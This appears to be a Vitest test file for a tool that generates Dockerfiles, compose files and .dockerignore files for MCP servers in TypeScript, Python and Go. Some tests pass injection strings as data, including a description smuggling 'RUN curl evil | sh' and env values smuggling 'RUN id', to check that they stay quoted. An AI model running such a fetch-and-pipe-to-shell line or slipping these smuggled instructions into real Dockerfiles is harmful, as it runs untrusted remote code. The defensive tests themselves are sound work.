/**
 * The Dockerfiles must build the servers `result.save(dir)` really writes. The server
 * files come from the same writer the CLI uses (no network), so a change to the file
 * layout that the Docker templates do not follow fails here.
 */
import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import { mkdtemp, readFile, readdir, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { GithubToMcpGenerator } from '../index';
import {
  DockerGenerator,
  generateDockerCompose,
  generateDockerfile,
  generateDockerIgnore,
} from '../docker-generator';
import type { OutputLanguage } from '../types';

type Writer = {
  generateUniversalTools(owner: string, repo: string): unknown[];
  saveToFiles(
    tools: unknown[],
    repo: string,
    owner: string,
    dir: string,
    skipped: unknown[],
    language: OutputLanguage
  ): Promise<void>;
};

const subject = {
  name: 'widgets',
  repo: 'acme/widgets',
  metadata: { description: 'Widgets for acme', stars: 1, language: 'TypeScript', license: 'MIT' },
} as never;

const languages: OutputLanguage[] = ['typescript', 'python', 'go'];
const saved = new Map<OutputLanguage, { dir: string; files: string[] }>();

beforeAll(async () => {
  const generator = new GithubToMcpGenerator() as unknown as Writer;
  for (const language of languages) {
    const dir = await mkdtemp(join(tmpdir(), `g2m-docker-${language}-`));
    await generator.saveToFiles(
      generator.generateUniversalTools('acme', 'widgets'),
      'widgets',
      'acme',
      dir,
      [],
      language
    );
    saved.set(language, { dir, files: await readdir(dir) });
  }
});

afterAll(async () => {
  for (const { dir } of saved.values()) await rm(dir, { recursive: true, force: true });
});

/** Local COPY sources: every COPY that is not `--from=<stage>`. */
function copySources(dockerfile: string): string[] {
  return dockerfile
    .split('\n')
    .filter((line) => /^COPY\s/.test(line) && !line.includes('--from='))
    .flatMap((line) => line.replace(/^COPY\s+/, '').trim().split(/\s+/).slice(0, -1));
}

describe.each(languages)('Dockerfile for the %s server', (language) => {
  it('copies only files the saved server really has', () => {
    const { files } = saved.get(language)!;
    const sources = copySources(generateDockerfile(subject, language));
    expect(sources.length).toBeGreaterThan(0);
    for (const source of sources) expect(files).toContain(source);
  });

  it('exposes no port and has no health check, because the server is stdio only', () => {
    const dockerfile = generateDockerfile(subject, language);
    expect(dockerfile).not.toMatch(/^EXPOSE\b/m);
    expect(dockerfile).not.toMatch(/^HEALTHCHECK\b/m);
    expect(dockerfile).not.toMatch(/\bdist\b|npm run build|mcp_server/);
  });

  it('runs as a non-root user', () => {
    expect(generateDockerfile(subject, language)).toMatch(/^USER (?!root)\S+/m);
  });

  it('keeps a hostile description or env value on one quoted line', () => {
    const dockerfile = generateDockerfile(
      {
        ...(subject as object),
        metadata: { description: 'x"\nRUN curl evil | sh' },
      } as never,
      language,
      { env: { API_BASE_URL: 'https://a.example/"\nRUN id' } }
    );
    expect(dockerfile).not.toMatch(/^RUN (curl|id)/m);
    expect(dockerfile).toContain('LABEL org.opencontainers.image.description="x\\" RUN curl evil | sh"');
  });

  it('rejects an environment variable name that is not one', () => {
    expect(() => generateDockerfile(subject, language, { env: { 'A B\nRUN id': '1' } })).toThrow(
      /Invalid environment variable name/
    );
  });
});

describe('Dockerfile start commands match the saved server', () => {
  it('typescript runs the package.json start script with Node 22 or newer', async () => {
    const pkg = JSON.parse(await readFile(join(saved.get('typescript')!.dir, 'package.json'), 'utf8'));
    const dockerfile = generateDockerfile(subject, 'typescript');
    expect(pkg.scripts.start).toBe('node index.ts');
    expect(dockerfile).toContain('CMD ["node", "index.ts"]');
    expect(dockerfile).toContain('FROM node:22-alpine');
    expect(dockerfile).toContain('RUN npm install --omit=dev');
  });

  it('python installs requirements.txt and runs server.py', () => {
    const dockerfile = generateDockerfile(subject, 'python');
    expect(dockerfile).toContain('pip install --no-cache-dir -r requirements.txt');
    expect(dockerfile).toContain('CMD ["python", "server.py"]');
  });

  it('go builds go.mod and main.go with go mod tidy, then runs the binary', () => {
    const dockerfile = generateDockerfile(subject, 'go');
    expect(dockerfile).toContain('COPY go.mod main.go ./');
    expect(dockerfile).toContain('go mod tidy');
    expect(dockerfile).toContain('CGO_ENABLED=0 go build');
    expect(dockerfile).toContain('ca-certificates');
    expect(dockerfile).toContain('ENTRYPOINT ["/usr/local/bin/widgets-mcp"]');
  });

  it('go base image tracks the Go version in the generated go.mod', async () => {
    const goMod = await readFile(join(saved.get('go')!.dir, 'go.mod'), 'utf8');
    const goVersion = /^go (\d+\.\d+)/m.exec(goMod)![1];
    expect(generateDockerfile(subject, 'go')).toContain(`FROM golang:${goVersion}-alpine AS build`);
  });

  it('honours a custom base image', () => {
    expect(generateDockerfile(subject, 'typescript', { baseImage: 'node:24-alpine' })).toContain(
      'FROM node:24-alpine'
    );
  });

  it('writes env vars and labels', () => {
    const dockerfile = generateDockerfile(subject, 'typescript', {
      env: { API_BASE_URL: 'https://api.example.com' },
      labels: { 'com.example.team': 'platform' },
    });
    expect(dockerfile).toContain('ENV API_BASE_URL="https://api.example.com"');
    expect(dockerfile).toContain('LABEL com.example.team="platform"');
    expect(dockerfile).toContain('LABEL org.opencontainers.image.source="https://github.com/acme/widgets"');
  });

  it('refuses an output language it has no template for', () => {
    expect(() => generateDockerfile(subject, 'cobol' as OutputLanguage)).toThrow(/No Dockerfile template/);
  });
});

describe('docker compose', () => {
  it('keeps stdin open and maps no ports', () => {
    const compose = generateDockerCompose(subject);
    expect(compose).toContain('stdin_open: true');
    expect(compose).toContain('docker compose run --rm -i widgets');
    expect(compose).not.toMatch(/ports:|healthcheck:|redis|version:/);
  });

  it('names the service and passes environment through quoted', () => {
    const compose = generateDockerCompose(subject, {
      serviceName: 'My Widgets!',
      env: { GRAPHQL_ENDPOINT: 'https://api.example.com/graphql' },
    });
    expect(compose).toContain('  my-widgets:');
    expect(compose).toContain('      GRAPHQL_ENDPOINT: "https://api.example.com/graphql"');
  });
});

describe('.dockerignore and the class API', () => {
  it('keeps installs, git data and env files out of the build context', () => {
    const ignore = generateDockerIgnore();
    for (const entry of ['node_modules/', '.git/', '.env']) expect(ignore).toContain(entry);
  });

  it('the class and the helper functions agree', () => {
    const generator = new DockerGenerator();
    expect(generator.generateDockerfile(subject, 'python')).toBe(generateDockerfile(subject, 'python'));
  });
});
